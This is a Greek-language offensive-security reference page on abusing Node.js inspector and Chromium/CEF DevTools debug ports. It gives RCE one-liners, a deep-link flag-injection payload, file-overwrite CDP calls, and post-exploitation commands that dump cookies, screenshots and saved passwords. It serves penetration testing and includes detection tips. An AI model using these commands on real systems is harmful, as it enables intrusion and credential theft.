# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Κατάχρηση επιθεωρητή Node/αποσφαλμάτωσης CEF

{{#include ../../banners/hacktricks-training.md}}

Ιστορικά πρακτικά παραδείγματα περιλαμβάνουν τον οδηγό Multimaster και την επίθεση στον αποσφαλματωτή του Visual Studio Code CVE-2019-1414· χρησιμοποιήστε τα ως πλαίσιο ανά έκδοση και όχι με την υπόθεση ότι κάθε τρέχων στόχος Electron ή Chromium παρέχει τα ίδια βασικά χαρακτηριστικά.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Βασικές πληροφορίες

[Από την τεκμηρίωση](https://nodejs.org/learn/getting-started/debugging): Όταν ξεκινά με τον διακόπτη `--inspect`, μια διεργασία Node.js δέχεται συνδέσεις από πελάτη αποσφαλμάτωσης. Από **προεπιλογή**, ακούει στη διεύθυνση και θύρα **`127.0.0.1:9229`**. Σε κάθε διεργασία εκχωρείται επίσης ένα **μοναδικό** **UUID**.<sup>[[4]](#references)</sup>

Οι πελάτες Inspector πρέπει να γνωρίζουν και να καθορίζουν τη διεύθυνση κεντρικού υπολογιστή, τη θύρα και το UUID για να συνδεθούν. Μια πλήρης διεύθυνση URL θα μοιάζει κάπως έτσι: `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Επειδή ο **αποσφαλματωτής έχει πλήρη πρόσβαση στο περιβάλλον εκτέλεσης του Node.js**, ένας κακόβουλος παράγοντας που μπορεί να συνδεθεί σε αυτή τη θύρα ενδέχεται να είναι σε θέση να εκτελέσει αυθαίρετο κώδικα εκ μέρους της διεργασίας Node.js (**πιθανή κλιμάκωση προνομίων**).<sup>[[4]](#references)</sup>

Υπάρχουν διάφοροι τρόποι εκκίνησης ενός inspector:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Όταν ξεκινάτε μια διεργασία υπό επιθεώρηση, θα εμφανιστεί κάτι σαν το εξής:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Οι διεργασίες που βασίζονται στο **CEF** (**Chromium Embedded Framework**) μπορούν να εκθέσουν έναν αποσφαλματωτή με το `--remote-debugging-port=9222`. Έτσι, το πρόγραμμα περιήγησης εκτίθεται μέσω του [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) και όχι μέσω ενός inspector του Node.js, επομένως τα ωφέλιμα φορτία που βασίζονται στο `process` του Node.js δεν εφαρμόζονται άμεσα από προεπιλογή.<sup>[[2]](#references)[[5]](#references)</sup>

Όταν ξεκινάτε ένα πρόγραμμα περιήγησης σε λειτουργία αποσφαλμάτωσης, θα εμφανιστεί κάτι σαν το εξής:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Εντοπισμός και χειρισμός ενός τελικού σημείου CDP

Τα τελικά σημεία εντοπισμού HTTP διακρίνουν το WebSocket του **προγράμματος περιήγησης** από τα WebSocket μεμονωμένων **στόχων** (καρτέλα, εργάτης, επέκταση κ.λπ.). Υποβάλετε ερώτημα στο `/json/version` για το τελικό σημείο του προγράμματος περιήγησης και στο `/json/list` για τους στόχους· οι επιστρεφόμενες τιμές `webSocketDebuggerUrl` μπορούν στη συνέχεια να χειριστούν απευθείας με μηνύματα τύπου JSON-RPC του CDP.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Για παράδειγμα, συνδεθείτε με `websocat "$BROWSER_WS"` και στείλτε `{"id":1,"method":"Target.getTargets"}` ή `{"id":2,"method":"Storage.getCookies"}`. Σε έναν στόχο σελίδας (`websocat "$PAGE_WS"`), το `Runtime.evaluate` εκτελείται σε εκείνη τη διεργασία απόδοσης και το `Page.captureScreenshot` επιστρέφει ένα στιγμιότυπο οθόνης κωδικοποιημένο σε base64. Το `document.cookie` δεν μπορεί να αποκαλύψει cookie `HttpOnly`, ενώ το `Storage.getCookies` ζητά από το πρόγραμμα περιήγησης τα cookie που αποθηκεύει.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Προγράμματα περιήγησης, WebSocket και πολιτική ίδιας προέλευσης <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Οι ιστότοποι που είναι ανοιχτοί σε ένα πρόγραμμα περιήγησης μπορούν να υποβάλλουν αιτήματα WebSocket και HTTP σύμφωνα με το μοντέλο ασφαλείας του προγράμματος περιήγησης. Απαιτείται μια **αρχική σύνδεση HTTP** για την **απόκτηση ενός μοναδικού αναγνωριστικού συνεδρίας αποσφαλμάτωσης**. Η **πολιτική ίδιας προέλευσης** **εμποδίζει** τους ιστότοπους να πραγματοποιούν **αυτή τη σύνδεση HTTP**. Για πρόσθετη προστασία από [**επιθέσεις επανασύνδεσης DNS**](https://en.wikipedia.org/wiki/DNS_rebinding), το Node.js επαληθεύει ότι οι κεφαλίδες **'Host'** της σύνδεσης καθορίζουν είτε μια **διεύθυνση IP** είτε ακριβώς το **`localhost`** .<sup>[[4]](#references)</sup>

> [!TIP]
> Αυτό το **μέτρο ασφαλείας αποτρέπει την εκτέλεση κώδικα μέσω εκμετάλλευσης του inspector** απλώς **στέλνοντας ένα αίτημα HTTP** (κάτι που θα μπορούσε να γίνει μέσω εκμετάλλευσης μιας ευπάθειας SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Εκκίνηση του inspector σε διεργασίες που εκτελούνται

Μπορείτε να στείλετε το **σήμα SIGUSR1** σε μια διεργασία nodejs που εκτελείται, για να την κάνετε να **εκκινήσει τον inspector** στην προεπιλεγμένη θύρα. Ωστόσο, σημειώστε ότι χρειάζεστε επαρκή δικαιώματα. Επομένως, αυτό μπορεί να σας δώσει **προνομιακή πρόσβαση σε πληροφορίες μέσα στη διεργασία** , αλλά όχι άμεση κλιμάκωση προνομίων.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Αυτό είναι χρήσιμο σε κοντέινερ, επειδή η **διακοπή της διεργασίας και η εκκίνηση μιας νέας** με `--inspect` **δεν αποτελεί επιλογή** , καθώς το **κοντέινερ** θα **τερματιστεί** μαζί με τη διεργασία.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Σύνδεση με τον inspector/debugger

Για σύνδεση σε ένα **πρόγραμμα περιήγησης βασισμένο στο Chromium**, μπορείτε να επισκεφθείτε τις διευθύνσεις `chrome://inspect` ή `edge://inspect` για το Chrome ή το Edge, αντίστοιχα. Κάνοντας κλικ στο κουμπί Configure, βεβαιωθείτε ότι αναφέρονται σωστά ο **κεντρικός υπολογιστής προορισμού και η θύρα** . Η εικόνα δείχνει ένα παράδειγμα απομακρυσμένης εκτέλεσης κώδικα (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Στη συνέχεια θα εμφανιστεί μια διεύθυνση URL για πρόσβαση στο πρόγραμμα εντοπισμού σφαλμάτων, π.χ. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Σύνδεση με τον inspector/debugger: Για σύνδεση σε ένα πρόγραμμα περιήγησης βασισμένο στο Chromium,...](<../../images/image (674).png>)

Χρησιμοποιώντας τη **γραμμή εντολών** , μπορείτε να συνδεθείτε σε ένα πρόγραμμα εντοπισμού σφαλμάτων/inspector με:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Το εργαλείο [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) σάς επιτρέπει να **βρείτε inspectors** που εκτελούνται τοπικά και να **εισάγετε κώδικα** σε αυτούς.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Σημειώστε ότι οι **εκμεταλλεύσεις RCE του NodeJS δεν θα λειτουργήσουν** αν συνδεθείτε σε ένα πρόγραμμα περιήγησης μέσω του [**πρωτοκόλλου Chrome DevTools**](https://chromedevtools.github.io/devtools-protocol/) (χρειάζεται να ελέγξετε το API για να βρείτε ενδιαφέρουσες δυνατότητες για να αξιοποιήσετε το πρωτόκολλο).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE στον debugger/inspector του NodeJS

> [!TIP]
> Αν αναζητάτε πληροφορίες για το πώς να αποκτήσετε [**RCE από XSS στο Electron, δείτε αυτήν τη σελίδα.**](../../desktop-application-security/electron-desktop-apps/index.html)

Μερικοί συνήθεις τρόποι απόκτησης **RCE** όταν μπορείτε να **συνδεθείτε** σε έναν **inspector** του Node είναι με τη χρήση πραγμάτων όπως τα παρακάτω (φαίνεται πως αυτό **δεν θα λειτουργήσει σε σύνδεση με το πρωτόκολλο Chrome DevTools**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Payloads του πρωτοκόλλου Chrome DevTools

Μπορείτε να δείτε το API εδώ: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
Σε αυτήν την ενότητα θα παραθέσω απλώς ενδιαφέρουσες χρήσεις που έχω εντοπίσει από άτομα που εκμεταλλεύτηκαν αυτό το πρωτόκολλο.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Περιορισμός προεπιλεγμένου προφίλ από το Chrome 136 και μετά

Από το **Chrome 136** και μετά, το Chrome αγνοεί τα `--remote-debugging-port` και `--remote-debugging-pipe` όταν αυτά στοχεύουν τον **προεπιλεγμένο κατάλογο δεδομένων του Chrome**. Ο διακόπτης πρέπει να χρησιμοποιείται μαζί με ένα μη τυπικό `--user-data-dir`, του οποίου το ξεχωριστό κλειδί κρυπτογράφησης και η απομονωμένη κατάσταση του προγράμματος περιήγησης εμποδίζουν την απλή τεχνική μέσω σημαίας να εκθέσει το κανονικό, πιστοποιημένο προφίλ του χρήστη. Δεν πρέπει να θεωρείται ότι αυτός ο περιορισμός, ο οποίος αφορά ειδικά το Chrome, καλύπτει παλαιότερες εκδόσεις του Chrome, το Chrome for Testing, εφαρμογές Electron/CEF ή άλλα παράγωγα του Chromium χωρίς επαλήθευση.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Επομένως, το γεγονός ότι βλέπετε μια ενεργή διεργασία Chrome που ξεκίνησε μόνο με `--remote-debugging-port` **δεν** αποδεικνύει ότι ενεργοποιήθηκε το CDP. Επιβεβαιώστε ότι υπάρχει listener και ελέγξτε το `/json/version`, και εξακριβώστε ποιο προφίλ χρησιμοποιεί στην πραγματικότητα.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Έγχυση παραμέτρων μέσω Deep Links

Στην περίπτωση του [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/), η Rhino Security ανακάλυψε ότι μια εφαρμογή βασισμένη στο CEF **καταχώριζε ένα προσαρμοσμένο UR**I στο σύστημα (workspaces://index.html) που λάμβανε το πλήρες URI και στη συνέχεια **εκκινούσε την εφαρμογή βασισμένη στο CEF** με μια διαμόρφωση που είχε εν μέρει δημιουργηθεί από αυτό το URI.<sup>[[8]](#references)</sup>

Ανακαλύφθηκε ότι οι παράμετροι του URI αποκωδικοποιούνταν από URL και χρησιμοποιούνταν για την εκκίνηση της βασικής εφαρμογής CEF, επιτρέποντας σε έναν χρήστη να **εισάγει** τη σημαία **`--gpu-launcher`** στη **γραμμή εντολών** και να εκτελεί αυθαίρετες εντολές.<sup>[[8]](#references)</sup>

Έτσι, ένα ωφέλιμο φορτίο όπως:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

Θα εκτελέσει το calc.exe.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Αντικατάσταση αρχείων

Αλλάξτε τον φάκελο στον οποίο **αποθηκεύονται τα ληφθέντα αρχεία** και κατεβάστε ένα αρχείο για να **αντικαταστήσετε** τον συχνά χρησιμοποιούμενο **πηγαίο κώδικα** της εφαρμογής με τον **κακόβουλο κώδικά** σας.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE και εξαγωγή δεδομένων μέσω WebDriver

Η STAR Labs έδειξε ότι οι εκτεθειμένες υπηρεσίες WebDriver/CDP μπορούν να επιτρέψουν την ανάγνωση αυθαίρετων αρχείων και την απομακρυσμένη εκτέλεση κώδικα (RCE)· σε ορισμένες διαμορφώσεις, η αλλοίωση DNS μπορεί να ολοκληρώσει την αλυσίδα εκμετάλλευσης.<sup>[[9]](#references)</sup>

Η υπηρεσία WebDriver του ChromeDriver είναι ξεχωριστή από το Chrome DevTools/CDP. Η δυνατότητα [`goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) επιλέγει το εκτελέσιμο αρχείο του προγράμματος περιήγησης που εκκινείται για μια νέα συνεδρία. Αν ένας μη προνομιούχος καλών έχει πρόσβαση σε μια υπηρεσία ChromeDriver που εκτελείται ως root και υποβάλει συνεδρία με διαδρομή εκτελέσιμου αρχείου που ελέγχει ο ίδιος, η εκκίνηση αυτή μπορεί να παραβιάσει το όριο προνομίων της υπηρεσίας. Μια κενή απόκριση `/sessions` δεν αρκεί για να διαπιστωθεί αν μπορούν να δημιουργηθούν νέες συνεδρίες. Εξετάστε τον κάτοχο της διεργασίας, την πραγματική δυνατότητα πρόσβασης στον listener, την εξουσιοδότηση συνεδριών, την πρόσβαση στο εκτελέσιμο αρχείο και τους περιορισμούς ασφαλείας προτού συμπεράνετε ότι η διαδρομή είναι αξιοποιήσιμη· το όνομα μιας διεργασίας ή η συνήθης θύρα δεν αρκούν. Οι [οδηγίες ασφαλείας της Google](https://developer.chrome.com/docs/chromedriver/security-considerations) συνιστούν την εκτέλεση του ChromeDriver με μη προνομιούχο λογαριασμό. Η παθητική απαρίθμηση δεν πρέπει να δημιουργεί συνεδρία WebDriver.

Για περισσότερες ιστορικές περιπτώσεις ασφάλειας σχετικά με τον αυτοματισμό προγραμμάτων περιήγησης και το Chromium, δείτε την ανάλυση του Counter WebDriver και τα ζητήματα 773, 1742 και 1944 του Project Zero.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Ενεργοποίηση CDP μέσα σε ενεργή διεργασία Chromium

Ο περιορισμός του Chrome για το προεπιλεγμένο προφίλ αποκλείει μόνο τη διαδρομή ενεργοποίησης μέσω γραμμής εντολών. Με επαρκή πρόσβαση ίδιου χρήστη για τον χειρισμό της διεργασίας του προγράμματος περιήγησης, τα αρχικά [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) και [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) του Cobalt Strike καλούν τη μη εξαγόμενη από το Chromium `content::DevToolsAgentHost::StartRemoteDebuggingServer` μέσα στην ήδη εκτελούμενη διεργασία `chrome.exe` ή `msedge.exe`. Επομένως, το endpoint ανήκει στο πραγματικό προφίλ, διατηρώντας τις καρτέλες, τις επεκτάσεις, τα cookies και την κατάσταση ελέγχου ταυτότητας.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Για συνήθεις διεργασίες Chrome/Edge x64, το BOF εντοπίζει το παράθυρο του προγράμματος περιήγησης και το φορτωμένο `chrome.dll`/`msedge.dll`, σαρώνει το απομακρυσμένο PE για υπογραφές με μάσκες, εκχωρεί stubs και ένα μπλοκ περιβάλλοντος, αντικαθιστά προσωρινά τη διαδικασία παραθύρου, και εκτελεί την τελική κλήση στο **νήμα UI** του προγράμματος περιήγησης. Οι σχετικές είσοδοι χρόνου εκτέλεσης είναι οι `StartRemoteDebuggingServer`, `operator new` του Chromium, `TCPServerSocketFactory::CreateForHttpServer` και ο πίνακας vtable του factory. Η εκτέλεση διακόπτεται αν οποιαδήποτε υποχρεωτική υπογραφή δεν έχει μοναδική αντιστοιχία.<sup>[[15]](#references)[[16]](#references)</sup>

Το BOF δέχεται λειτουργία προγράμματος περιήγησης και προαιρετική θύρα. Στη συνέχεια, το βοηθητικό σενάριό του μπορεί να επαληθεύσει το endpoint και να συλλέξει cookies· το `chrome-iso` είναι ξεχωριστή διαδρομή για το όριο απομόνωσης διεργασιών των Windows του Chrome.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

Η διαδρομή `chrome-iso` χρησιμοποιεί μόνο handles προς την απομονωμένη διεργασία που περιορίζονται σε ερωτήματα. Εντοπίζει το εγκατεστημένο `chrome.dll` του οποίου το μέγεθος εικόνας PE αντιστοιχεί στη ζωντανή διεργασία, επιλύει σύμβολα από εκείνη την τοπική εικόνα, και χρησιμοποιεί τη διανομή `WindowImpl` του Chromium, μαζί με το σύγχρονο `WM_COPYDATA` και ένα hook User32 από υπάρχουσα εικόνα, για να φτάσει στο νήμα UI.<sup>[[16]](#references)</sup>

> [!WARNING]
> Πρόκειται για τεχνική **χειρισμού διεργασίας προγράμματος περιήγησης μετά την παραβίαση** , όχι για παράκαμψη δικτύου χωρίς έλεγχο ταυτότητας. Εξαρτάται από την έκδοση, επειδή τα σχετικά σύμβολα C++ δεν εξάγονται και μπορεί να αλλάξουν μετά από ενημερώσεις του προγράμματος περιήγησης.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Ανανέωση υπογραφών μετά από ενημερώσεις προγράμματος περιήγησης

Χρησιμοποιήστε την ακριβή έκδοση του `chrome.dll` ή του `msedge.dll` που είναι εγκατεστημένη στον στόχο και το αντίστοιχο PDB. Το `symchk.exe` από το Windows SDK πραγματοποιεί λήψη των συμβόλων· στη συνέχεια, τα σενάρια του αποθετηρίου εντοπίζουν το `StartRemoteDebuggingServer`, εξάγουν τις εισόδους του allocator/socket factory ή επικυρώνουν κάθε υπογραφή που είναι ενσωματωμένη στο BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Δεν πρέπει να αντικαθίσταται ένα αποτέλεσμα με μηδενικές ή πολλαπλές αντιστοιχίες με μια αυθαίρετη διεύθυνση. Αν ένα γνωστό μοτίβο `operator new` ή `CreateForHttpServer` έχει αλλάξει υπερβολικά ώστε να χρησιμοποιηθεί ως βάση για νέα μάσκα, χρησιμοποιήστε το `pe_signature_finder.py` με το PDB για να εξετάσετε αυτό το σύμβολο και να εξαγάγετε μια ακολουθία byte μοναδική στη μονάδα-στόχο.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Εξαγωγή δεδομένων από πρόγραμμα περιήγησης με έλεγχο ταυτότητας μέσω του CDP Toolkit

Αυτή η τεχνική δεν αποκρυπτογραφεί την App-Bound Encryption (ABE) εκτός σύνδεσης ούτε καταργεί τη σύνδεση με τη συσκευή. Αντίθετα, αντιμετωπίζει το νόμιμο πρόγραμμα περιήγησης ως **oracle αποκρυπτογράφησης και διαμεσολαβητή αλληλεπίδρασης με έλεγχο ταυτότητας**: το `Storage.getCookies` ζητά από το ενεργό πρόγραμμα περιήγησης το χώρο αποθήκευσης των cookie του, ενώ οι ροές εργασιών πλοήγησης/μετάδοσης οθόνης διατηρούν τα αιτήματα, τον χώρο αποθήκευσης, τον εταιρικό έλεγχο ταυτότητας και τη συμπεριφορά που συνδέεται με τη συσκευή μέσα στο υπάρχον πρόγραμμα περιήγησης του θύματος.<sup>[[17]](#references)[[18]](#references)</sup>

Αφού δρομολογήσει τον ακροατή CDP loopback μέσω του pivot του χειριστή, το [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) μπορεί να απαριθμήσει και να συλλέξει συνήθη τεχνουργήματα.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

Τα `discover`, `tabs list`, `cookies dump` και `tabs screenshot` είναι κυρίως περιτυλίγματα γύρω από τα `/json/version`, τη λίστα στόχων, το `Storage.getCookies` και το `Page.captureScreenshot`. Το ιστορικό, οι σελιδοδείκτες, οι επεκτάσεις και τα μεταδεδομένα κωδικών πρόσβασης απαιτούν αντίθετα έναν προσωρινό στόχο WebUI `chrome://`/`edge://`: το toolkit περιμένει να αποδοθεί η επιφάνεια, εξετάζει το μοντέλο ή το DOM της, συλλέγει το αποτέλεσμα και κλείνει τον στόχο.<sup>[[17]](#references)[[18]](#references)</sup>

Το `saved-passwords dump` προχωρά περισσότερο: ανοίγει την πραγματική προέλευση των αποθηκευμένων συνδέσεων, εστιάζει σε ένα πεδίο διαπιστευτηρίων, επιλέγει την εγγενή πρόταση αυτόματης συμπλήρωσης χρησιμοποιώντας συμβάντα εισόδου CDP και διαβάζει τις συμπληρωμένες τιμές. Η προέλευση/θύρα/διαδρομή πρέπει να ταιριάζει στενά με το realm των αποθηκευμένων κωδικών πρόσβασης· η ορατή λειτουργία είναι η αξιόπιστη προεπιλογή, επειδή το αναδυόμενο παράθυρο προτάσεων είναι εγγενές περιβάλλον εργασίας του προγράμματος περιήγησης.<sup>[[17]](#references)[[18]](#references)</sup>

Για ζωντανή αλληλεπίδραση, το `browser-takeover screencast` μεταδίδει καρέ και στέλνει είσοδο σε έναν πραγματικό στόχο (συμπεριλαμβανομένων των λειτουργιών παρασκηνίου ή εκτός οθόνης). Το `browser-takeover proxy` αντίθετα δέχεται τοπικά αιτήματα HTTP και HTTPS `CONNECT` και εκτελεί αιτήματα προς upstream μέσω κρυφών στόχων Chrome, με εναλλακτική χρήση καρτελών παρασκηνίου όταν οι κρυφοί στόχοι δεν είναι διαθέσιμοι· έτσι διατηρείται το περιβάλλον δικτύου/ελέγχου ταυτότητας του θύματος, αλλά η πιστότητα είναι χαμηλότερη για σύνθετες εφαρμογές στην πλευρά του client, επειδή το πρόγραμμα περιήγησης του χειριστή αποδίδει το περιεχόμενο που επιστρέφεται.<sup>[[17]](#references)[[18]](#references)</sup>

Για ανίχνευση, μην βασίζεστε μόνο στην τηλεμετρία γραμμής εντολών `--remote-debugging-*`· συσχετίστε επίσης ασυνήθιστα handles και λειτουργίες μνήμης με διεργασίες προγράμματος περιήγησης (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, δημιουργία νημάτων), έγχυση DLL και απροσδόκητες υποδοχές ακρόασης loopback που ανήκουν σε Chrome/Edge.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Μετά την εκμετάλλευση

Σε πραγματικό περιβάλλον και **μετά την παραβίαση** ενός υπολογιστή χρήστη που χρησιμοποιεί πρόγραμμα περιήγησης βασισμένο στο Chromium, μια παλαιότερη τεχνική ήταν η επανεκκίνηση του προγράμματος περιήγησης με ενεργοποιημένο τον εντοπισμό σφαλμάτων και η προώθηση της θύρας loopback. Αυτό μπορεί να εκθέσει την κατάσταση περιήγησης του θύματος σε προϊόντα/εκδόσεις που εξακολουθούν να αποδέχονται το επιλεγμένο προφίλ, αλλά το Chrome 136+ δεν θα το εφαρμόσει στον προεπιλεγμένο κατάλογο δεδομένων του.<sup>[[7]](#references)[[14]](#references)</sup>

Η αρχική εντολή επανεκκίνησης διατηρείται παρακάτω για παλαιότερους στόχους ή στόχους συγκεκριμένων εκδόσεων. Η δεύτερη εντολή είναι η υποστηριζόμενη μορφή για το τρέχον Chrome, αλλά δημιουργεί ένα απομονωμένο προφίλ αντί να ανοίξει ξανά την κανονική κατάσταση του θύματος με έλεγχο ταυτότητας.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Για τεχνικές επανεκκίνησης Chromium, επεκτάσεων και CDP ειδικά για macOS, ανατρέξτε στο [macOS Chromium Injection](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [HackTheBox - Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - Εργαλείο επιθεώρησης και εκμετάλλευσης του CEF/Chromium debugger](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Απομακρυσμένη εκτέλεση κώδικα στο Visual Studio Code μέσω του Chrome DevTools Debugger](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Οδηγός εντοπισμού σφαλμάτων Node.js - Ξεκινώντας](https://nodejs.org/learn/getting-started/debugging)
- [5] [Πρωτόκολλο Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [Ανάλυση corCTF 2021 - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Μετά την εκμετάλλευση: Κατάχρηση της λειτουργίας εντοπισμού σφαλμάτων του Chrome για απομακρυσμένη παρατήρηση και έλεγχο περιόδων περιήγησης](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: Απομακρυσμένη εκτέλεση κώδικα στο AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Μιλάς σε μένα; - RCE μέσω WebDriver με επαναδέσμευση DNS και CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver - Από bot σε RCE](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero, ζήτημα 773 (ανιχνευτής σφαλμάτων Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero, ζήτημα 1742 (ανιχνευτής σφαλμάτων Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
